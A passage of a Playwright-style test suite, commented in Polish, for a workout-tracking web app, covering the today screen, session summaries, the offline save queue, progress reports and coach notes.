  await p.clock.setFixedTime(new Date('2026-10-06T16:00:00'));
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.$('#main .dz'), null);                                        // dziś jest trening do zrobienia: zwykły widok
  await light(p, '.set[data-o="1"][data-s="1"]', 'S');
  await p.evaluate(() => stopRest());
  await endSess(p); await p.waitForSelector('#sheet .dn-t');
  await p.waitForSelector('#dn-st[data-st="ok"]');
  assert.equal((await p.textContent('#sheet [data-close]')).trim(), 'Gotowe');
  await p.click('#sheet [data-close]'); await p.waitForSelector('#main .dz-ok');
  assert.equal(await p.textContent('#title'), 'Dziś');
  assert.equal(await p.$('#main .set'), null);                                       // zapisany trening schowany
  assert.match(await p.textContent('.dz-ok .td-s'), /FBW A · zapisany/);
  assert.equal(await p.textContent('.dz-nx .td-t'), 'FBW B');
  assert.match(await p.textContent('.dz-nx .td-e'), /^Następny · .+ 08\.10 · za 2 dni$/);
  assert.match((await p.textContent('.dz-nx .td-s')).replace(/\s+/g, ' '), /1 ćwiczenie · 3 serie · ok\. \d+ min/);
  assert.match((await p.textContent('.dz-cal .td-t')).replace(/\s+/g, ' '), /^1 trening$/);         // 4 tygodnie zamiast „Ten tydzień” (30.12)
  assert.match(await p.getAttribute('.dz-cal [data-md="2026-10-08"]', 'aria-label'), /zaplanowany/);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `dzis-${scheme}.png`) }); }
  await p.click('#dz-done'); await p.waitForSelector('#main .set[data-o="1"]');       // zapisany trening da się obejrzeć i poprawić
  assert.match(await p.textContent('#eyebrow'), /zrobiona\u00a0✓/);   // twarda spacja: ✓ nie przechodzi do nowej linii (5.12)
  await p.click('#nav [data-tab="trening"]'); await p.waitForSelector('#main .dz-ok');   // drugie dotknięcie „Trening” = ekran Dziś
  await p.click('#dz-next'); await p.waitForSelector('#main .set[data-o="1"]');
  assert.equal(await p.textContent('#title'), 'FBW B');
  await p.reload(); await p.waitForSelector('#main .dz-ok');                           // ponowne otwarcie: podgląd bez wpisów nie zatrzymuje
  assert.deepEqual(p.errors, []);
  await ctx.close();
});
test('Ekran Dziś: dzień wolny (następny jutro, „Otwórz”)', async () => {
  const { ctx, p } = await page([], false, { data: HOMED(), home: true });
  await p.clock.setFixedTime(new Date('2026-10-07T09:00:00'));
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#main .dz-nx');
  assert.equal(await p.$('#main .dz-ok'), null);
  assert.match(await p.textContent('.dz-nx .td-e'), /^Dziś wolne · następny · .+ 08\.10 · jutro$/);
  assert.equal((await p.textContent('#dz-next')).trim(), 'Otwórz');
  await p.click('#dz-next'); await p.waitForSelector('#main .set[data-o="1"]');
  assert.equal(await p.textContent('#title'), 'FBW B');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// 30.12.2026: po ostatnim treningu z planu aplikacja otwierała zrobioną jednostkę zamiast ekranu „Dziś”
const ENDD = (plan, extra) => Object.assign({}, DATA, { plan, logs: [], sessions: [{ id: 'robert|1|T1', tydzien: 1, jednostka: 'T1', czas_min: 77, start: '2026-10-06T16:00:00', samopoczucie: 4 }] }, extra);
for (const scheme of ['light', 'dark']) for (const simple of [true, false]) test(`Ekran Dziś ${scheme} ${simple ? 'PROSTY' : 'PRO'}: koniec planu = ostatni trening i kalendarz 4 tygodni, nie zrobiona jednostka`, async () => {
  const { ctx, p } = await page([], false, { data: ENDD(DATA.plan, { cfg: Object.assign({}, DATA.cfg, { simple }) }), scheme, home: true });
  await p.clock.setFixedTime(new Date('2026-10-08T06:49:00'));
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#main .dz-cal');
  assert.equal(await p.$('#main .set'), null);
  assert.equal(await p.textContent('#title'), 'Dziś');
  assert.match(await p.textContent('.dz-nx .td-t'), /Brak kolejnych treningów w planie/);
  assert.match(await p.textContent('.dz-ok .td-e'), /^Ostatni trening · .+ 06\.10 · 2 dni temu$/);
  assert.equal(await p.$$eval('.dz-cal [data-md]', x => x.length), 28);
  assert.deepEqual(await p.$$eval('.dz-cal .mo-d.done', x => x.map(b => b.dataset.md)), ['2026-10-06']);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `dzis-koniec-${simple ? 'prosty' : 'pro'}-${scheme}.png`) }); }
  await p.click('.dz-cal [data-md="2026-10-06"]'); await p.waitForSelector('#postep .mo-sel [data-mu]');    // dzień = Postęp → Miesiąc z tym dniem
  await p.click('#nav [data-tab="trening"]'); await p.waitForSelector('#dz-mo');
  await p.click('#dz-mo'); await p.waitForSelector('#postep .mo-g'); assert.equal(await p.$('#postep .mo-sel'), null);
  await p.click('#nav [data-tab="trening"]'); await p.click('#dz-own'); await p.waitForSelector('#sheet:not([hidden])');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});
test('Ekran Dziś: zaległy trening na górze, gdy dalej nic nie ma w planie', async () => {
  const late = d => Object.assign({}, DATA.plan[0], d), { ctx, p } = await page([], false, { data: ENDD(DATA.plan.concat([late({ day: 'T2', title: 'FBW B', date: '2026-10-08' }), late({ day: 'T3', title: 'FBW C', date: '2026-10-09' })])), home: true });
  await p.clock.setFixedTime(new Date('2026-10-12T08:00:00'));
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#dz-late');
  assert.equal(await p.textContent('.dz-nx .td-t'), 'FBW B');
  assert.match(await p.textContent('.dz-nx'), /i jeszcze 1 w Planie/);
  await p.click('#dz-late'); await p.waitForSelector('#main .set'); assert.equal(await p.textContent('#title'), 'FBW B');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});
test('Powrót z tła następnego dnia: ekran startowy od nowa; tego samego dnia bez zmian', async () => {
  const { ctx, p } = await page([], false, { data: ENDD(DATA.plan), home: true, ar: true });
  await p.clock.install({ time: new Date('2026-10-06T18:00:00') });
  await p.goto(base + '?k=kabc'); await p.click('#dz-done'); await p.waitForSelector('#main .set');
  await setHidden(p, true); await p.clock.fastForward(60000); await setHidden(p, false);
  await p.waitForTimeout(200); assert.equal(await p.$('#main .dz'), null);                    // oglądany trening zostaje
  await setHidden(p, true); await p.clock.fastForward(36 * 3600e3); await setHidden(p, false);
  await p.waitForSelector('#main .dz-cal'); assert.equal(await p.$('#main .set'), null);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const scheme of ['light', 'dark']) test(`Trening zrobiony ${scheme}: okno po zapisie jednostki, porównanie z poprzednią T1, rekord, przejście do Postępu`, async () => {
  const calls = [];
  const data = Object.assign({}, PROG, { sessions: PROG.sessions.slice() });       // atrapa pamięta zapisaną jednostkę jak serwer
  const { ctx, p } = await page(calls, false, { data, scheme, api: b => { if (b.fn === 'logSession') data.sessions.push({ id: 'robert|8|T1', tydzien: 8, jednostka: 'T1', czas_min: b.args[0].minutes, start: b.args[0].start }); } });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.match(await p.textContent('#eyebrow'), /tydz\. 4 · T1/);                    // tydz. 8 = 4. tydzień bloku B2
  for (const n of [1, 2, 3]) await light(p, `.set[data-o="1"][data-s="${n}"]`, 'S');
  await p.evaluate(() => stopRest());
  await endSess(p); await p.waitForSelector('#sheet .dn-t');
  assert.equal(calls.filter(c => c.fn === 'logSession').length, 1);
  assert.match(await p.textContent('#sheet-t'), /Trening zrobiony/);
  const tiles = await p.$$eval('#sheet .dn-t div', d => d.map(x => x.textContent.replace(/\s+/g, ' ').trim()));
  assert.match(tiles[0], /^Czas1 min$/);                                             // poprzednio 60 min: ponad 30 min różnicy = bez porównania
  assert.match(tiles[1], /^Serie3 \/ 6$/);
  assert.match(tiles[2], /^Tonaż1\s?800 kg19% mniej$/);                                  // 3 × 120 × 5 wobec 2 228 kg tydzień wcześniej
  assert.match(await p.textContent('#sheet .dn-cmp'), /Porównanie z poprzednim razem: T1, /);
  assert.match((await p.textContent('#sheet .kv')).replace(/\s+/g, ' '), /Przysiad tylny · e1RM, \+3,1 kg ?148 kg/);   // 120 × (1 + 7/30) wobec 144,9
  assert.equal((await p.$$('#sheet .kv')).length, 1);                               // rwanie bez podejść: bez rekordu
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `zrobiony-${scheme}.png`) }); }
  await p.click('#dn-go'); await p.waitForSelector('#postep .card');
  await p.waitForTimeout(200);
  assert.equal(calls.filter(c => c.fn === 'getData').length, 2);                    // Postęp dociąga świeże dane z serwera
  assert.equal(await p.$eval('#sheet', e => e.hidden), true);
  assert.equal(await p.$eval('[data-pt="tyd"]', b => b.getAttribute('aria-selected')), 'true');
  // poprawka zapisanej jednostki: bez okna, sam komunikat
  await p.click('#nav [data-tab="trening"]'); await p.fill('#smin', '62'); await endSess(p); await p.waitForTimeout(200);
  assert.equal(await p.$eval('#sheet', e => e.hidden), true);
  assert.equal(await p.textContent('#toast'), 'Zmiany zapisane.');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// P01 przeglądu Antigravity (2.12): zapis dopisany w trakcie wysyłania kolejki nie znika, dwa flush() nie wysyłają dwa razy,
// po błędzie sieci kolejność zostaje, nowy zapis przy niepustej kolejce idzie za starszymi; kolejka sprzed 2.12 (bez id) działa
test('kolejka offline: zapis w trakcie wysyłania zostaje, jedna wysyłka naraz, kolejność FIFO, stara kolejka bez id', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const sent = []; let down = new Set();                           // down: numery serii, przy których „gaśnie sieć”
  await ctx.unroute('**/macros/**');
  await ctx.route('**/macros/**', async r => {
    const b = JSON.parse(r.request().postData() || '{}');
    if (b.fn === 'logSet') { const s = b.args[0].set; if (down.has(s)) return r.abort(); await new Promise(z => setTimeout(z, 150)); sent.push(s + ':' + b.args[0].kg); }
    await r.fulfill({ status: 200, headers: { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'application/json' }, body: JSON.stringify({ ok: true, result: b.fn === 'getData' ? DATA : { ok: true } }) });
  });
  const set = (s, kg) => ({ week: 1, day: 'T1', order: 1, set: s, kg, reps: 6, rpe: 8, done: true });
  // 1) stara kolejka (bez id) z trzema seriami; w trakcie wysyłki drugi flush() i nowa seria 4 przez send()
  await p.evaluate(q => localStorage.setItem('q_kabc', JSON.stringify(q)), [1, 2, 3].map(s => ({ fn: 'logSet', payload: set(s, 50), t: Date.now() })));
  const r1 = await p.evaluate(async s4 => {
    const a = flush(); await new Promise(z => setTimeout(z, 50));
    const b = flush(), c = send('logSet', s4).then(() => 'ok', e => 'błąd: ' + e.message);
    await Promise.all([a, b]); return { c: await c, q: JSON.parse(localStorage.getItem('q_kabc')), sync: document.querySelector('#sync').dataset.st };
  }, set(4, 50));
  assert.deepEqual(sent, ['1:50', '2:50', '3:50', '4:50']);         // każda seria raz, w kolejności; seria 4 nie przepadła
  assert.equal(r1.c, 'ok'); assert.deepEqual(r1.q, []); assert.equal(r1.sync, 'ok');
  // 2) sieć gaśnie przy serii 2: wysyłka staje, 2 i 3 zostają w kolejce w tej samej kolejności; poprawka serii 2 (85 kg) idzie za starszym 80 kg
  sent.length = 0; down = new Set([2]);
  await p.evaluate(q => localStorage.setItem('q_kabc', JSON.stringify(q)), [[1, 80], [2, 80], [3, 80]].map(([s, kg]) => ({ fn: 'logSet', payload: set(s, kg), t: Date.now() })));
  const r2 = await p.evaluate(async s2 => { await flush(); const c = await send('logSet', s2).then(() => 'ok', e => 'kolejka: ' + e.message);
    return { c, q: JSON.parse(localStorage.getItem('q_kabc')).map(x => x.payload.set + ':' + x.payload.kg + ':' + !!x.id) }; }, set(2, 85));
  assert.deepEqual(sent, ['1:80']);
  assert.match(r2.c, /^kolejka: offline – w kolejce/);
  assert.deepEqual(r2.q, ['2:80:true', '3:80:true', '2:85:true']);
  down = new Set();
  await p.evaluate(() => flush());
  assert.deepEqual(sent, ['1:80', '2:80', '3:80', '2:85']);         // na końcu w arkuszu zostaje nowsze 85 kg
  assert.deepEqual(await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc'))), []);
  // 3) serwer odrzuca jedną pozycję: zostaje w kolejce, reszta przechodzi; zapis z send() nie ponawia jej, flush() z load / online tak
  sent.length = 0;
  await ctx.unroute('**/macros/**');
  let tries = 0;
  await ctx.route('**/macros/**', async r => {
    const b = JSON.parse(r.request().postData() || '{}'), bad = b.fn === 'logNote';
    if (bad) tries++; if (b.fn === 'logSet') sent.push(b.args[0].set + ':' + b.args[0].kg);
    await r.fulfill({ status: 200, headers: { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'application/json' }, body: JSON.stringify(bad ? { ok: false, error: 'zły zapis' } : { ok: true, result: { ok: true } }) });
  });
  await p.evaluate(q => localStorage.setItem('q_kabc', JSON.stringify(q)), [{ fn: 'logNote', payload: { week: 1, day: 'T1', order: 1, note: 'x' }, t: Date.now() }, { fn: 'logSet', payload: set(1, 60), t: Date.now() }]);
  await p.evaluate(() => flush());
  assert.deepEqual(sent, ['1:60']); assert.equal(tries, 1);
  await p.evaluate(s => send('logSet', s).catch(() => {}), set(2, 60));
  assert.deepEqual(sent, ['1:60', '2:60']); assert.equal(tries, 1);
  assert.deepEqual((await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc')))).map(x => x.fn), ['logNote']);
  await p.evaluate(() => flush()); assert.equal(tries, 2);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// 23.12: okno otwiera się przed odpowiedzią serwera, linia #dn-st mówi, czy trener już ma trening; zwierzak z ruchem wg treningu
for (const scheme of ['light', 'dark']) for (const simple of [true, false]) test(`Trening zrobiony od razu (${simple ? 'PROSTY' : 'PRO'}, ${scheme}): „Wysyłam…” → „Trener ma…”, miś w ruchu, poziom, jedno zapytanie`, async () => {
  const calls = [], { ctx, p } = await page(calls, false, { scheme, motion: true, data: Object.assign({}, PROG, { cfg: Object.assign({}, PROG.cfg, { simple }) }) });
  try {
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
    for (const n of [1, 2, 3]) await light(p, `.set[data-o="1"][data-s="${n}"]`, 'S');
    await callsOf(calls, 'logSet', 3); await p.evaluate(() => stopRest());
    let go; const gate = new Promise(z => { go = z; });                             // serwer „myśli”, dopóki test go nie puści
    await ctx.route('**/macros/**', async r => { if (/logSession/.test(r.request().postData() || '')) await gate; return r.fallback(); });
    await p.evaluate(() => { const b = document.querySelector('#saveSess'); b.click(); if (document.querySelector('.s-warn')) b.click(); b.click(); });
    await p.waitForSelector('#sheet #dn-st[data-st="go"]');
    assert.match(await p.textContent('#dn-st'), /Wysyłam do trenera…/);
    assert.equal(await p.getAttribute('#sheet .zwk', 'data-moves'), 'przysiad taniec');     // przysiad, potem taniec, bo jest rekord
    await p.waitForSelector('#sheet .zwk.on video');
    // bez tła: róg płótna i rysunku przezroczysty, środek misia kryje
    assert.deepEqual(await p.evaluate(() => { const at = e => { const c = document.createElement('canvas'); c.width = 480; c.height = 510; const x = c.getContext('2d'); x.drawImage(e, 0, 0, 480, 510);
      return [x.getImageData(4, 4, 1, 1).data[3], x.getImageData(240, 280, 1, 1).data[3]]; };
      return [at(document.querySelector('#sheet .zwk canvas')), at(document.querySelector('#sheet .zwk img'))]; }), [[0, 255], [0, 255]]);
    assert.match(await p.textContent('#sheet .zwl'), /Poziom \d+.*\+\d+ pkt: trening 100.*rekord 50.*do poziomu \d+ brakuje \d+/s);
    assert.ok(await p.evaluate(() => +localStorage.getItem('pet_kabc') >= 100));
    assert.deepEqual(await a11y(p), []);
    go(); await p.waitForSelector('#dn-st[data-st="ok"]');
    assert.match(await p.textContent('#dn-st'), /Trener ma Twój trening · \d\d:\d\d/);
    assert.equal(calls.filter(c => c.fn === 'logSession').length, 1);
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true });
      await p.screenshot({ path: path.join(SCREENS, `zrobiony-mis-${simple ? 'prosty' : 'pro'}-${scheme}.png`) }); }
    assert.deepEqual(p.errors, []);
  } finally { await ctx.close(); }
});

test('zwierzak: telefon nie odtwarza filmu albo ograniczony ruch = zostaje rysunek', async () => {
  for (const motion of [true, false]) {
    const { ctx, p } = await page([], false, { data: PROG, motion });
    await ctx.addInitScript(() => { HTMLMediaElement.prototype.play = () => Promise.reject(new Error('NotAllowedError')); });   // np. iPhone w oszczędzaniu baterii
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]'); await p.evaluate(() => stopRest());
    await light(p, '.set[data-o="1"][data-s="1"]', 'S'); await endSess(p); await p.waitForSelector('#sheet .zwk img');
    await p.waitForTimeout(600);
    assert.equal(await p.$('#sheet .zwk video'), null); assert.equal(await p.$('#sheet .zwk canvas'), null); assert.equal(await p.$('#sheet .zwk.on'), null);
    assert.ok(await p.$eval('#sheet .zwk img', i => i.complete && i.naturalWidth > 0));
    assert.deepEqual(p.errors, []); await ctx.close();
  }
});

for (const scheme of ['light', 'dark']) test(`stare dane (${scheme}): fiszka „Pokazuję dane z …” i pasek ruchu, potem „aktualne”; bez sieci „Nadal dane z …”; świeże dane bez fiszki`, async () => {
  let gate = Promise.resolve(), down = false;
  const { ctx, p } = await page([], false, { data: PROG, scheme });
  await ctx.route('**/macros/**', async r => { await gate; return down ? r.abort() : r.fallback(); });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#sync[data-st="ok"]');
  assert.equal(await p.$('#stl'), null);                                            // pierwsze wejście: nie ma starych danych
  const old = h => p.evaluate(h => localStorage.setItem('sa_kabc', String(Date.now() - h * 36e5)), h);
  let go; gate = new Promise(z => { go = z; });
  await old(1); await p.reload(); await p.waitForSelector('#sync[data-st="load"]');
  assert.equal(await p.$('#stl'), null); assert.ok(await p.$('body.loading'));      // godzinę stare: tylko pasek
  go(); await p.waitForSelector('#sync[data-st="ok"]'); assert.equal(await p.$('body.loading'), null);
  gate = new Promise(z => { go = z; }); await old(50); await p.reload(); await p.waitForSelector('#stl[data-st="load"]');
  assert.match(await p.textContent('#stl'), /Pokazuję dane z \d+\.\d+, \d\d:\d\dPobieram nowe…/);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `stare-dane-${scheme}.png`) }); }
  go(); await p.waitForSelector('#stl[data-st="ok"]'); assert.equal(await p.textContent('#stl'), 'Dane są już aktualne');
  await p.waitForSelector('#stl', { state: 'hidden' });
  gate = Promise.resolve(); down = true; await old(50); await p.reload(); await p.waitForSelector('#stl[data-st="net"]');
  assert.match(await p.textContent('#stl'), /^Nadal dane z /);
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Trening zrobiony bez sieci: okno z dopiskiem, zapis w kolejce; pierwsza jednostka bez porównania i rekordów', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(100);
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.evaluate(() => stopRest());
  await endSess(p); await p.waitForSelector('#sheet .dn-t');
  await p.waitForSelector('#dn-st[data-st="q"]');
  assert.match(await p.textContent('#dn-st'), /czeka w telefonie/);
  assert.equal(await p.$('#sheet .kv'), null);
  assert.equal(await p.$$eval('#sheet .dn-t small', x => x.length), 0);
  assert.deepEqual((await p.evaluate(() => JSON.parse(localStorage.getItem('q_kabc')))).map(x => x.fn), ['logSession']);
  await p.click('#sheet [data-close]');
  assert.equal(await p.$eval('#sheet', e => e.hidden), true);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const scheme of ['light', 'dark']) test(`Postęp → Blok ${scheme}: raport po bloku, ◀ ▶ między blokami, notatka trenera do bloku`, async () => {
  const data = Object.assign({}, PROG, { blockNotes: { B1: 'Dobry blok: przysiad rośnie równo.\nW B2 więcej rwania.' } });
  const { ctx, p } = await page([], false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="blok"]'); await p.waitForSelector('#postep .dn-t');
  const kv = () => p.$$eval('#postep .kv', r => r.map(x => x.querySelector('span').textContent + ' = ' + x.querySelector('b').textContent).join('\n'));
  // domyślnie ostatni blok: B2, ostatni dzień planu (tydz. 8, wczoraj) minął bez treningu → zakończony, 3 z 4
  assert.match(await p.textContent('#postep .wk-t'), /Blok B2 · zakończony.*tydz\. 5–8/s);
  assert.match(await p.textContent('#postep .dn-t'), /Wykonanie\s*75 %\s*3 z 4 treningów/);
  assert.equal(await p.$eval('[data-pb]', b => b.dataset.pb), 'B1');
  assert.equal(await p.$eval('.wk-a[aria-label="Następny blok"]', b => b.disabled), true);
  assert.equal(await p.$('#postep .bl-note'), null);                                 // B2 bez notatki trenera
  await p.click('[data-pb="B1"]');
  assert.match(await p.textContent('#postep .wk-t'), /Blok B1 · zakończony.*tydz\. 1–4/s);
  assert.match(await p.textContent('#postep .dn-t'), /Wykonanie\s*100 %\s*4 z 4 treningów/);
  assert.match(await p.textContent('#postep .dn-t'), /Czas\s*4 h 20\s*4 × ok\. 65 min/);   // 60 + 60 + 60 + 80 min
  const t = await kv();
  assert.match(t, /^ Przysiad tylny · e1RM, \+7,3% = 126 → 136 kg$/m);              // 102,5 → 110 kg × 5 @ 8
  assert.match(t, /^ Rwanie · najcięższe zaliczone = 70 kg$/m);
  assert.match(t, /^RPE sesji · 6 · 6 · 6 · 9 = śr\. 6,8$/m);
  assert.match(t, /^Dyspozycja = 4× dobra$/m);
  assert.equal((await p.$$('#postep svg.chart .pt')).length, 4);
  assert.equal(await p.textContent('#postep .bl-note'), 'Dobry blok: przysiad rośnie równo.\nW B2 więcej rwania.');
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `postep-blok-${scheme}.png`), fullPage: true });
  await p.click('[data-pt="sila"]'); await p.click('[data-pt="blok"]');
  assert.match(await p.textContent('#postep .wk-t'), /Blok B1/);                     // wybrany blok zostaje przy zmianie zakładki
  assert.deepEqual(p.external, []); assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Postęp → Blok: plan bez bloków = karta z przejściem do treningu', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="postep"]'); await p.click('[data-pt="blok"]');
  assert.match(await p.textContent('#postep .es'), /Tu będzie raport z bloku/);
  await p.click('#postep [data-go="trening"]'); await p.waitForSelector('.set');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

for (const scheme of ['light', 'dark']) test(`Notatka trenera do jednostki ${scheme}: karta „Od trenera” nad treningiem, w trybie skupienia tylko na pierwszym kroku`, async () => {
  const note = 'Dziś lżej w przysiadzie.\nJeśli kolano boli > 3/10, zamień na goblet <b>.';
  const data = Object.assign({}, PRO, { plan: PRO.plan.map(r => Object.assign({}, r, r.order === 2 ? { unote: note } : {})) });
  const { ctx, p } = await page([], false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  assert.equal(await p.textContent('#unote p'), note);                                // tekst, nie HTML
  assert.ok(await p.$eval('#unote', e => e.compareDocumentPosition(document.querySelector('#today')) & Node.DOCUMENT_POSITION_FOLLOWING));
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `notatka-jednostki-${scheme}.png`) });
  await p.click('#umore'); await p.click('#fx-sw'); await p.waitForSelector('#fx-next');
  assert.equal(await p.isVisible('#unote'), true);
  await p.click('#fx-next'); assert.equal(await p.isVisible('#unote'), false);
  assert.deepEqual(p.errors, []);
  await ctx.close();
  const { ctx: c2, p: p2 } = await page([], false, { data: PRO });                  // jednostka bez notatki: bez karty
  await p2.goto(base + '?k=kabc'); await p2.waitForSelector('.set');
  assert.equal(await p2.$('#unote'), null);
  await c2.close();
});

for (const scheme of ['light', 'dark']) test(`Postęp → Tydzień ${scheme}: wykonanie, rekordy, odczucia, przełączanie tygodni`, async () => {
  // każdy tydzień kalendarzowy ma dokładnie jedną jednostkę PROG (co 7 dni); ostatnia zrobiona (tydz. 7) jest sprzed 8 dni,
  // czyli zwykle w poprzednim tygodniu kalendarzowym, a w poniedziałek dwa tygodnie wstecz (26.10 test przez to nie przechodził)
  const mon = d => { const x = new Date(d); x.setHours(12, 0, 0, 0); x.setDate(x.getDate() - (x.getDay() + 6) % 7); return x; };
  const back = Math.round((mon(new Date()) - mon(PROG.sessions[6].data + 'T12:00:00')) / (7 * 864e5));
  const data = Object.assign({}, PROG, { sessions: PROG.sessions.map(x => Object.assign({}, x, { bol: 'kolano:2' })),
    logs: PROG.logs.concat(PROG.sessions.map(x => ({ id: x.id.replace('|T1', '|T1') + '|3|0', tydzien: x.tydzien, jednostka: 'T1', data: x.data, nr_cw: 3, cwiczenie: 'Face pull', seria: 0, typ: 'SKIP', uwagi: 'brak czasu', wykonane: '' }))) });
  const { ctx, p } = await page([], false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="postep"]');
  assert.equal(await p.$eval('[data-pt="tyd"]', b => b.getAttribute('aria-selected')), 'true');
  const auto = !!(await p.$('#postep .wk-hint'));                                    // pusty bieżący tydzień: od razu poprzedni (1.12)
  if (auto) assert.match(await p.textContent('#postep .wk-hint'), /W tym tygodniu jeszcze nic, więc pokazuję poprzedni/);
  if (!auto) assert.equal(await p.$eval('[data-pw="1"]', b => b.disabled), true);   // dalej niż bieżący tydzień się nie da
  for (let i = auto ? 1 : 0; i < back; i++) await p.click('[data-pw="-1"]');
  const t = (await p.$$eval('#postep .kv', r => r.map(x => x.querySelector('span').textContent + ' = ' + x.querySelector('b').textContent))).join('\n');
  assert.match(t, /^Treningi z planu · T1 ✓ = 1 z 1$/m);
  assert.match(t, /^Serie · w planie = 6 z 6$/m);
  assert.match(t, /^Tonaż · ▲ \d+% wobec śr\. 4 tyg\. = [\d\s]+ kg$/m);
  assert.match(t, /^Czas = 1 h 0 min$/m);
  assert.deepEqual(await p.$$eval('#postep .card', c => c.map(x => x.querySelector('.cn').textContent)), ['Wykonanie', 'Rekordy tygodnia', 'Jak było', 'Do zauważenia']);
  assert.match(t, / Przysiad tylny · e1RM, \+[\d,]+ kg = [\d,]+ kg$/m); assert.match(t, / Rwanie · zaliczone, \+2,5 kg = 7\d,5 kg$/m);
  assert.match(t, /^RPE sesji · 6 = śr\. 6$/m); assert.match(t, /^Ból · kolano = max 2\/10$/m); assert.match(t, /^Dyspozycja = 1× dobra$/m);
  assert.match(t, /^Pominięte: Face pull · brak czasu = T1$/m);
  assert.equal(await p.$eval('[data-pw="0"]', b => b.getAttribute('aria-pressed')), null);
  assert.deepEqual(await a11y(p), []);
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, `postep-tydzien-${scheme}.png`), fullPage: true });
  await p.click('[data-pw="0"]');
  assert.equal(await p.$eval('[data-pw="0"]', b => b.getAttribute('aria-pressed')), 'true');
  assert.deepEqual(p.external, []); assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Postęp: bez historii czytelne komunikaty zamiast pustych wykresów', async () => {
  const { ctx, p } = await page([], false, { data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.click('#nav [data-tab="postep"]');
  assert.match(await p.textContent('#postep'), /W tym tygodniu jeszcze nic/);              // domyślnie Tydzień
  await p.click('[data-pt="sila"]');
  assert.match(await p.textContent('#postep'), /Wykres pojawi się po pierwszych treningach/);
  await p.click('[data-pt="obj"]'); assert.match(await p.textContent('#postep'), /Objętość pojawi się/);
  await p.click('[data-pt="dys"]'); assert.match(await p.textContent('#postep'), /po pierwszych zapisach na ekranie Dyspozycja/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// 4.12 (nagranie z Androida): przewinięty pasek zakładek dostawał klasę „fl” (zanikanie z lewej), a .fl to też etykieta pola
// z display:grid; pasek przeskakiwał flex ↔ grid przy każdym przewinięciu, zakładki uciekały spod palca i dotknięcie nic nie zmieniało
test('Postęp: przewinięty pasek zakładek zostaje w rzędzie i reaguje na dotknięcie', async () => {
  const { ctx, p } = await page([], false, { data: PRO, touch: true });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set');
  await p.tap('#nav [data-tab="postep"]');
  await p.$eval('#postep .tabs', t => { t.scrollLeft = t.scrollWidth; });
  await p.waitForTimeout(100);
  const st = await p.$eval('#postep .tabs', t => [getComputedStyle(t).display, t.scrollLeft > 2, t.classList.contains('fdl')]);
  assert.deepEqual(st, ['flex', true, true]);                                         // dalej rząd, przewinięty, zanika z lewej
  await p.tap('[data-pt="dys"]');
  assert.equal(await p.$eval('[data-pt="dys"]', b => b.getAttribute('aria-selected')), 'true');
  await p.tap('[data-pt="sila"]');
  assert.equal(await p.$eval('[data-pt="sila"]', b => b.getAttribute('aria-selected')), 'true');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// --- uwagi klientów 12.10: „Wszystko jak w planie” i przypadkowy start czasu ---
test('„Wszystko jak w planie”: znika po ręcznym odhaczeniu serii, wraca po wyczyszczeniu, nigdy „0 serii”', async () => {
  const calls = [];
  const { ctx, p } = await page(calls);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.isVisible('[data-all="1"]'), true);
